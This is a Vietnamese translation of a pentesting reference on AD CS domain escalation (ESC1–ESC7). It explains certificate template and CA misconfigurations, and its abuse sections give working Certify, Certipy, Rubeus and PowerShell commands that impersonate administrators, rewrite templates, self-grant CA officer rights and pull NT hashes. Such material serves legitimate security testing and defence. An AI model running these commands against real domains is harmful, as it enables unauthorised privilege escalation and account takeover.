# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Leo thang trong miền AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Đây là phần tóm tắt các mục về kỹ thuật leo thang trong những bài viết:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Mẫu chứng chỉ cấu hình sai - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Giải thích

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Giải thích về mẫu chứng chỉ cấu hình sai - ESC1

- **CA doanh nghiệp cấp quyền đăng ký cho người dùng có đặc quyền thấp.**
- **Không yêu cầu người quản lý phê duyệt.**
- **Không cần chữ ký của nhân sự được ủy quyền.**
- **Bộ mô tả bảo mật trên các mẫu chứng chỉ có quyền quá rộng, cho phép người dùng có đặc quyền thấp nhận được quyền đăng ký.**
- **Các mẫu chứng chỉ được cấu hình để xác định EKU hỗ trợ xác thực:**
  - Các mã Extended Key Usage (EKU) như Client Authentication (OID 1.3.6.1.5.5.7.3.2), PKINIT Client Authentication (1.3.6.1.5.2.3.4), Smart Card Logon (OID 1.3.6.1.4.1.311.20.2.2), Any Purpose (OID 2.5.29.37.0) hoặc không có EKU (SubCA) được đưa vào.
- **Mẫu cho phép người yêu cầu đưa subjectAltName vào Yêu cầu ký chứng chỉ (CSR):**
  - Nếu có subjectAltName (SAN) trong chứng chỉ, Active Directory (AD) sẽ ưu tiên SAN này để xác minh danh tính. Điều này có nghĩa là bằng cách chỉ định SAN trong CSR, có thể yêu cầu cấp chứng chỉ để mạo danh bất kỳ người dùng nào (ví dụ: quản trị viên miền). Việc người yêu cầu có thể chỉ định SAN hay không được thể hiện trong đối tượng AD của mẫu chứng chỉ thông qua thuộc tính `mspki-certificate-name-flag`. Thuộc tính này là một bitmask; nếu có cờ `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, người yêu cầu được phép chỉ định SAN.

> [!CAUTION]
> Các thiết đặt này cho thấy đây là một mẫu có khả năng thuộc ESC1, chứ không chứng minh đã hoàn tất một đường dẫn mạo danh. Hãy kiểm tra xem principal mục tiêu có thể đăng ký trên CA phát hành mẫu hay không, việc đăng ký với CA có được cho phép hay không và chứng chỉ được cấp có đáp ứng các quy tắc ánh xạ SID mạnh của điểm cuối xác thực hay không. Các KDC hiện đã được vá có thể từ chối UPN được yêu cầu nếu SID của chứng chỉ không khớp với mục tiêu; xem [hướng dẫn ánh xạ chứng chỉ của Microsoft](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Quyền đăng ký được cấp cho **Domain Computers** có thể khiến một danh tính máy tính được tạo sẵn đủ điều kiện đăng ký, ngay cả khi người dùng ban đầu không thể đăng ký. Đánh giá riêng quyền của principal máy tính. Hãy kiểm tra `msPKI-Minimal-Key-Size` trước khi gửi yêu cầu: mẫu yêu cầu khóa RSA 4096 bit sẽ từ chối khóa mặc định 2048 bit của máy khách. SID mục tiêu được cung cấp trong yêu cầu chỉ có thể giải quyết tình trạng SID không khớp nếu CA và KDC chấp nhận chứng chỉ và ánh xạ tương ứng; chỉ riêng cờ của mẫu hoặc ACE Enroll đều không chứng minh được điều đó.

Đôi khi tính năng này được bật để hỗ trợ các sản phẩm hoặc dịch vụ triển khai tự động tạo chứng chỉ HTTPS hoặc chứng chỉ máy chủ, hoặc do thiếu hiểu biết.

Cần lưu ý rằng việc tạo chứng chỉ bằng tùy chọn này sẽ kích hoạt cảnh báo, nhưng điều này không xảy ra khi một mẫu chứng chỉ hiện có (chẳng hạn như mẫu `WebServer`, có bật `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) được sao chép rồi chỉnh sửa để thêm OID xác thực.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Khai thác

Để **tìm các mẫu chứng chỉ dễ bị tấn công** , bạn có thể chạy:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Để **khai thác lỗ hổng này nhằm mạo danh quản trị viên** , bạn có thể chạy:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Sau đó, bạn có thể chuyển **chứng chỉ sang định dạng `.pfx`** và dùng lại để **xác thực bằng Rubeus hoặc certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Có thể dùng các tệp nhị phân Windows "Certreq.exe" và "Certutil.exe" để tạo PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Có thể liệt kê các mẫu chứng chỉ trong lược đồ cấu hình của rừng AD, cụ thể là những mẫu không yêu cầu phê duyệt hoặc chữ ký, có EKU Xác thực máy khách hoặc Đăng nhập bằng thẻ thông minh, và bật cờ `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, bằng cách chạy truy vấn LDAP sau:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Mẫu chứng chỉ cấu hình sai - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Giải thích

Kịch bản khai thác thứ hai là một biến thể của kịch bản thứ nhất:

1. CA doanh nghiệp cấp quyền đăng ký cho người dùng có ít đặc quyền.
2. Yêu cầu phê duyệt của quản lý bị vô hiệu hóa.
3. Không yêu cầu chữ ký được ủy quyền.
4. Bộ mô tả bảo mật quá rộng trên mẫu chứng chỉ cấp quyền đăng ký chứng chỉ cho người dùng có ít đặc quyền.
5. **Mẫu chứng chỉ được cấu hình để bao gồm EKU Any Purpose hoặc không có EKU.**

**EKU Any Purpose** cho phép kẻ tấn công lấy chứng chỉ để dùng cho **bất kỳ mục đích nào**, bao gồm xác thực máy khách, xác thực máy chủ, ký mã, v.v. Có thể áp dụng **kỹ thuật dùng cho ESC3** để khai thác kịch bản này.

Chứng chỉ **không có EKU**, hoạt động như chứng chỉ CA cấp dưới, có thể bị khai thác cho **bất kỳ mục đích nào** và **cũng có thể được dùng để ký chứng chỉ mới**. Do đó, kẻ tấn công có thể chỉ định EKU hoặc trường tùy ý trong chứng chỉ mới bằng cách sử dụng chứng chỉ CA cấp dưới.

Tuy nhiên, chứng chỉ mới được tạo để **xác thực miền** sẽ không hoạt động nếu CA cấp dưới không được đối tượng **`NTAuthCertificates`** tin cậy; đây là thiết lập mặc định. Dù vậy, kẻ tấn công vẫn có thể tạo **chứng chỉ mới với bất kỳ EKU nào** và các giá trị chứng chỉ tùy ý. Những chứng chỉ này có thể bị **khai thác** cho nhiều mục đích khác nhau (ví dụ: ký mã, xác thực máy chủ, v.v.) và có thể gây ảnh hưởng đáng kể đến các ứng dụng khác trong mạng như SAML, AD FS hoặc IPSec.<sup>[[6]](#references)</sup>

Để liệt kê các mẫu phù hợp với kịch bản này trong lược đồ cấu hình của rừng AD, có thể chạy truy vấn LDAP sau:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Mẫu tác nhân đăng ký cấu hình sai - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Giải thích

Tình huống này tương tự tình huống thứ nhất và thứ hai, nhưng **lạm dụng** một **EKU khác** (Certificate Request Agent) và **2 mẫu chứng chỉ khác nhau** (do đó có 2 bộ yêu cầu),

**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), được gọi là **Enrollment Agent** trong tài liệu của Microsoft, cho phép một principal **đăng ký nhận** **chứng chỉ** **thay mặt người dùng khác**.

**“Enrollment agent”** đăng ký trong một **mẫu chứng chỉ** như vậy và dùng **chứng chỉ thu được để đồng ký CSR thay mặt người dùng kia**. Sau đó, nó **gửi** **CSR đã được đồng ký** đến CA, đăng ký trong một **mẫu chứng chỉ** **cho phép “đăng ký thay mặt”**, và CA trả về **chứng chỉ thuộc về người dùng “khác”**.<sup>[[6]](#references)</sup>

**Yêu cầu 1:**

- CA doanh nghiệp cấp quyền đăng ký cho người dùng có đặc quyền thấp.
- Không yêu cầu người quản lý phê duyệt.
- Không yêu cầu chữ ký được ủy quyền.
- Bộ mô tả bảo mật của mẫu chứng chỉ quá dễ dãi, cấp quyền đăng ký cho người dùng có đặc quyền thấp.
- Mẫu chứng chỉ có EKU Certificate Request Agent, cho phép yêu cầu các mẫu chứng chỉ khác thay mặt cho các principal khác.

**Yêu cầu 2:**

- CA doanh nghiệp cấp quyền đăng ký cho người dùng có đặc quyền thấp.
- Có thể bỏ qua bước phê duyệt của người quản lý.
- Mẫu đích phiên bản 1 có thể chấp nhận enrollment agent mà không có các cơ chế kiểm soát chính sách phát hành chi tiết mới hơn; với phiên bản 2 trở lên, hãy đánh giá các yêu cầu phát hành theo chính sách ứng dụng và chữ ký được ủy quyền thay vì loại trừ mẫu chỉ dựa trên phiên bản.
- Một EKU được xác định trong mẫu chứng chỉ cho phép xác thực miền.
- CA không áp dụng các giới hạn đối với enrollment agent.

Mẫu đích cũng phải được CA đã chọn phát hành, cho phép tài khoản đích đăng ký và hỗ trợ mục đích sử dụng xác thực miền dự kiến. Kiểm tra các thuộc tính subject/SAN bắt buộc trên tài khoản đó; ví dụ, mẫu lấy email subject từ AD không thể cấp chứng chỉ cho tài khoản thiếu giá trị `mail` bắt buộc. Chỉ có chứng chỉ agent thì chưa đáp ứng các điều kiện của mẫu đích.

### <span class="translation-source-anchor" id="abuse-1"></span>Khai thác

Bạn có thể dùng [**Certify**](https://github.com/GhostPack/Certify) hoặc [**Certipy**](https://github.com/ly4k/Certipy) để khai thác tình huống này:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

CA doanh nghiệp có thể giới hạn **người dùng** được phép **nhận** **chứng chỉ enrollment agent**, các mẫu chứng chỉ cho phép **agent** đăng ký, và **các tài khoản** mà enrollment agent được phép đại diện. Thực hiện việc này bằng cách mở snap-in `certsrc.msc` **snap-in**, **nhấp chuột phải vào CA**, **nhấp vào Properties**, rồi **chuyển** đến thẻ “Enrollment Agents”.

Tuy nhiên, cần lưu ý rằng cài đặt **mặc định** cho các CA là “**Không hạn chế các tác nhân đăng ký**.” Khi quản trị viên bật giới hạn đối với tác nhân đăng ký và đặt thành “Restrict enrollment agents”, cấu hình mặc định vẫn cực kỳ dễ dãi. Cấu hình này cho phép **Mọi người** có quyền đăng ký vào tất cả các mẫu với tư cách bất kỳ ai.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Các PoC PowerShell chỉ dành cho Windows với Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) thực hiện ESC1 và ESC2/ESC3 mà không cần Certify hoặc Certipy. Các tập lệnh của công cụ tạo khóa RSA 2048 bit có thể xuất bằng API COM `X509Enrollment`, dựng yêu cầu PKCS#10, tìm đối tượng `pKIEnrollmentService` đầu tiên qua LDAP, gửi yêu cầu thông qua `CertificateAuthority.Request`, cài đặt phản hồi vào `Cert:\CurrentUser\My` và xuất PFX được mã hóa Base64. Tập lệnh ESC1 thêm SAN UPN do kẻ tấn công chọn (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, giá trị `0xb`), trong khi các tập lệnh ESC2/ESC3 dùng chứng chỉ đầu tiên để ký yêu cầu PKCS#7 thay mặt người khác.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Các tập lệnh in chuỗi Base64 của **PFX**, trong đó có khóa riêng, để dùng trực tiếp với Rubeus. Không thay thế bằng `[Convert]::ToBase64String($cert.RawData)`: `RawData` chỉ mã hóa chứng chỉ công khai và không thể ký yêu cầu PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Kiểm soát truy cập mẫu chứng chỉ dễ bị tấn công - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Giải thích**

**Bộ mô tả bảo mật** trên **các mẫu chứng chỉ** xác định **quyền** mà các **principal AD** cụ thể có đối với mẫu.

Nếu **kẻ tấn công** có đủ **quyền** để **thay đổi** một **mẫu** và **thiết lập** bất kỳ **cấu hình sai có thể khai thác** nào được nêu trong **các phần trước**, thì có thể tạo điều kiện leo thang đặc quyền.

Các quyền đáng chú ý áp dụng cho mẫu chứng chỉ gồm:<sup>[[6]](#references)</sup>

- **Owner:** Cấp quyền kiểm soát ngầm định đối với đối tượng, cho phép sửa đổi bất kỳ thuộc tính nào.
- **FullControl:** Cấp toàn quyền đối với đối tượng, bao gồm khả năng sửa đổi mọi thuộc tính.
- **WriteOwner:** Cho phép thay đổi chủ sở hữu của đối tượng thành một principal do kẻ tấn công kiểm soát.
- **WriteDacl:** Cho phép điều chỉnh các quyền kiểm soát truy cập, có khả năng cấp FullControl cho kẻ tấn công.
- **WriteProperty:** Cho phép chỉnh sửa mọi thuộc tính của đối tượng.

Đồng thời kiểm tra DACL trên vùng chứa `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Một ACE `CreateChild` phù hợp, áp dụng trong phạm vi lớp [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), hoặc quyền kiểm soát toàn diện trên diện rộng, có thể được dùng để tạo đối tượng mẫu mới. [Tài liệu của Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) cho biết vùng chứa lưu trữ các đối tượng mẫu này. Kiểm tra các ACE từ chối khớp và tính kế thừa trước khi xác định việc tạo đối tượng có hiệu lực hay không. Một mẫu đã tạo tự nó không cấp chứng chỉ: CA phải phát hành mẫu đó, principal yêu cầu cần có quyền đăng ký và chứng chỉ phải ánh xạ tới danh tính dự kiến tại điểm cuối xác thực.

### <span class="translation-source-anchor" id="abuse-2"></span>Lạm dụng

Để xác định các principal có quyền chỉnh sửa mẫu và các đối tượng PKI khác, hãy liệt kê bằng Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Ví dụ về một kiểu leo thang đặc quyền tương tự trường hợp trước:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 xảy ra khi người dùng có quyền ghi đối với một mẫu chứng chỉ. Chẳng hạn, có thể lạm dụng quyền này để ghi đè cấu hình mẫu chứng chỉ, khiến mẫu dễ bị tấn công theo ESC1.

Một mẫu vốn cho phép bên đăng ký cung cấp chủ thể nhưng chỉ có mục đích sử dụng Server Authentication thì tự nó không phải là mẫu dùng để đăng nhập người dùng. Khi có quyền kiểm soát mẫu thực tế, kẻ tấn công có thể thay đổi các EKU xác thực hoặc chính sách ứng dụng của mẫu trước khi yêu cầu chứng chỉ; [Microsoft giải thích mục đích đăng nhập của EKU Smartcard Logon](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Xác minh rằng CA phát hành mẫu đã sửa đổi, người yêu cầu có thể đăng ký, các yêu cầu phê duyệt/chữ ký được đáp ứng và chứng chỉ được cấp ánh xạ tới tài khoản dự kiến. Cụ thể, [các bộ điều khiển miền đã vá ở chế độ Thực thi đầy đủ](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) từ chối chứng chỉ không có ánh xạ mạnh; việc thêm UPN mục tiêu vào yêu cầu không giúp vượt qua yêu cầu đó.

Như ta có thể thấy trong đường dẫn ở trên, chỉ `JOHNPC` có các đặc quyền này, nhưng người dùng `JOHN` của chúng ta có cạnh `AddKeyCredentialLink` mới tới `JOHNPC`. Vì kỹ thuật này liên quan đến chứng chỉ nên tôi cũng đã triển khai cuộc tấn công này, kỹ thuật này được gọi là [Thông tin xác thực bóng](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Sau đây là cái nhìn sơ lược về lệnh `shadow auto` của Certipy để lấy hàm băm NT của nạn nhân.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** có thể ghi đè cấu hình của một mẫu chứng chỉ chỉ bằng một lệnh. Theo **mặc định**, Certipy sẽ **ghi đè** cấu hình để khiến mẫu **dễ bị tấn công theo ESC1**. Ta cũng có thể chỉ định tham số **`-save-old` để lưu cấu hình cũ**, việc này sẽ hữu ích khi **khôi phục** cấu hình sau cuộc tấn công.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Kiểm soát truy cập đối tượng PKI dễ bị tấn công - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Giải thích

Mạng lưới rộng lớn các mối quan hệ dựa trên ACL liên kết với nhau, bao gồm nhiều đối tượng ngoài các mẫu chứng chỉ và cơ quan cấp chứng chỉ, có thể ảnh hưởng đến tính bảo mật của toàn bộ hệ thống AD CS. Các đối tượng có thể tác động đáng kể đến bảo mật này bao gồm:

- Đối tượng máy tính AD của máy chủ CA, vốn có thể bị xâm phạm thông qua các cơ chế như S4U2Self hoặc S4U2Proxy.
- Máy chủ RPC/DCOM của máy chủ CA.
- Mọi đối tượng AD hậu duệ hoặc vùng chứa nào nằm trong đường dẫn vùng chứa cụ thể `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Đường dẫn này bao gồm nhưng không giới hạn ở các vùng chứa và đối tượng như vùng chứa Certificate Templates, vùng chứa Certification Authorities, đối tượng NTAuthCertificates và vùng chứa Enrollment Services.

Tính bảo mật của hệ thống PKI có thể bị xâm phạm nếu kẻ tấn công có ít đặc quyền giành được quyền kiểm soát bất kỳ thành phần trọng yếu nào trong số này.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Giải thích

Chủ đề được đề cập trong [**bài đăng của CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) cũng đề cập đến những tác động của cờ **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , như Microsoft đã nêu. Khi được kích hoạt trên Cơ quan cấp chứng chỉ (CA), cấu hình này cho phép đưa **các giá trị do người dùng xác định** vào **tên thay thế của chủ thể** cho **bất kỳ yêu cầu nào**, kể cả những yêu cầu được tạo từ Active Directory®. Do đó, thiết lập này cho phép **kẻ xâm nhập** đăng ký chứng chỉ thông qua **bất kỳ mẫu nào** được cấu hình để **xác thực** trong miền—cụ thể là những mẫu cho phép người dùng **không có đặc quyền** đăng ký, chẳng hạn như mẫu User tiêu chuẩn. Nhờ đó, kẻ xâm nhập có thể lấy được chứng chỉ, cho phép xác thực với tư cách quản trị viên miền hoặc **bất kỳ thực thể đang hoạt động nào khác** trong miền.<sup>[[9]](#references)</sup>

**Lưu ý**: Cách thêm **tên thay thế** vào Yêu cầu ký chứng chỉ (CSR) thông qua đối số `-attrib "SAN:"` trong `certreq.exe` (được gọi là “Cặp tên-giá trị”) có sự **khác biệt** so với chiến lược khai thác SAN trong ESC1. Ở đây, điểm khác biệt nằm ở **cách thông tin tài khoản được đóng gói**—trong một thuộc tính chứng chỉ thay vì một phần mở rộng.

### <span class="translation-source-anchor" id="abuse-3"></span>Khai thác

Để xác minh cài đặt đã được kích hoạt hay chưa, các tổ chức có thể dùng lệnh sau với `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Thao tác này về cơ bản sử dụng **truy cập sổ đăng ký từ xa**, vì vậy có thể dùng cách khác như sau:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Các công cụ như [**Certify**](https://github.com/GhostPack/Certify) và [**Certipy**](https://github.com/ly4k/Certipy) có thể phát hiện cấu hình sai này và khai thác nó:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Để thay đổi các cài đặt này, nếu có quyền **quản trị miền** hoặc quyền tương đương, bạn có thể thực thi lệnh sau từ bất kỳ máy trạm nào:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Để tắt cấu hình này trong môi trường của bạn, hãy xóa cờ bằng lệnh:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Sau các bản cập nhật bảo mật tháng 5 năm 2022, các **chứng chỉ** mới được cấp sẽ chứa một **phần mở rộng bảo mật** bao gồm thuộc tính **`objectSid` của người yêu cầu**. Đối với ESC1, SID này được suy ra từ SAN được chỉ định. Tuy nhiên, với **ESC6**, SID phản ánh **`objectSid` của người yêu cầu**, chứ không phải SAN.\
> Để khai thác ESC6, hệ thống cần dễ bị tấn công bởi ESC10 (Ánh xạ chứng chỉ yếu), vốn ưu tiên **SAN hơn phần mở rộng bảo mật mới**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Kiểm soát truy cập vào Cơ quan cấp chứng chỉ dễ bị tấn công - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Tấn công 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Giải thích

Kiểm soát truy cập đối với cơ quan cấp chứng chỉ được duy trì thông qua một tập hợp quyền chi phối các hoạt động của CA. Có thể xem các quyền này bằng cách mở `certsrv.msc`, nhấp chuột phải vào CA, chọn thuộc tính rồi chuyển đến tab Security. Ngoài ra, có thể liệt kê các quyền bằng mô-đun PSPKI với những lệnh như:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Điều này cung cấp thông tin chi tiết về các quyền chính, cụ thể là **`ManageCA`** và **`ManageCertificates`**, tương ứng với vai trò “quản trị viên CA” và “quản lý chứng chỉ”.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Lạm dụng

Có quyền **`ManageCA`** trên một cơ quan cấp chứng chỉ cho phép principal thao túng từ xa các thiết lập bằng PSPKI. Việc này bao gồm bật/tắt cờ **`EDITF_ATTRIBUTESUBJECTALTNAME2`** để cho phép chỉ định SAN trong bất kỳ mẫu nào, một khía cạnh then chốt của việc leo thang đặc quyền miền.

Có thể đơn giản hóa quy trình này bằng cách sử dụng lệnh ghép ngắn **Enable-PolicyModuleFlag** của PSPKI, cho phép sửa đổi mà không cần tương tác trực tiếp với giao diện đồ họa.

Có quyền **`ManageCertificates`** cho phép phê duyệt các yêu cầu đang chờ, qua đó vô hiệu hóa biện pháp bảo vệ "CA certificate manager approval".

Có thể sử dụng kết hợp các mô-đun **Certify** và **PSPKI** để yêu cầu, phê duyệt và tải xuống chứng chỉ:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Tấn công 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Giải thích

> [!WARNING]
> Trong **cuộc tấn công trước** , các quyền **`Manage CA`** được dùng để **bật** cờ **EDITF_ATTRIBUTESUBJECTALTNAME2** nhằm thực hiện **cuộc tấn công ESC6**, nhưng việc này sẽ không có tác dụng cho đến khi dịch vụ CA (`CertSvc`) được khởi động lại. Khi người dùng có quyền truy cập `Manage CA`, người dùng cũng được phép **khởi động lại dịch vụ**. Tuy nhiên, điều đó **không có nghĩa là người dùng có thể khởi động lại dịch vụ từ xa**. Hơn nữa, **ESC6 có thể không hoạt động ngay sau khi cài đặt** trong hầu hết các môi trường đã được vá, do các bản cập nhật bảo mật tháng 5 năm 2022.

Vì vậy, ở đây sẽ trình bày một cuộc tấn công khác.

Perquisites:

- Chỉ cần quyền **`ManageCA`**
- Quyền **`Manage Certificates`** (có thể được cấp từ **`ManageCA`**)
- Mẫu chứng chỉ **`SubCA`** phải được **bật** (có thể bật từ **`ManageCA`**)

Kỹ thuật này dựa trên thực tế là người dùng có quyền truy cập `Manage CA` _và_ `Manage Certificates` có thể **phát hành các yêu cầu chứng chỉ bị từ chối**. Mẫu chứng chỉ **`SubCA`** **dễ bị tấn công ESC1**, nhưng **chỉ quản trị viên** mới có thể đăng ký mẫu này. Do đó, một **người dùng** có thể **yêu cầu** đăng ký mẫu **`SubCA`** — yêu cầu này sẽ bị **từ chối** — nhưng **sau đó được người quản lý phê duyệt**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Lạm dụng

Bạn có thể **tự cấp cho mình quyền truy cập `Manage Certificates`** bằng cách thêm người dùng của mình làm cán bộ mới.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Có thể **bật trên CA** mẫu **`SubCA`** bằng tham số `-enable-template`. Theo mặc định, mẫu `SubCA` được bật.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

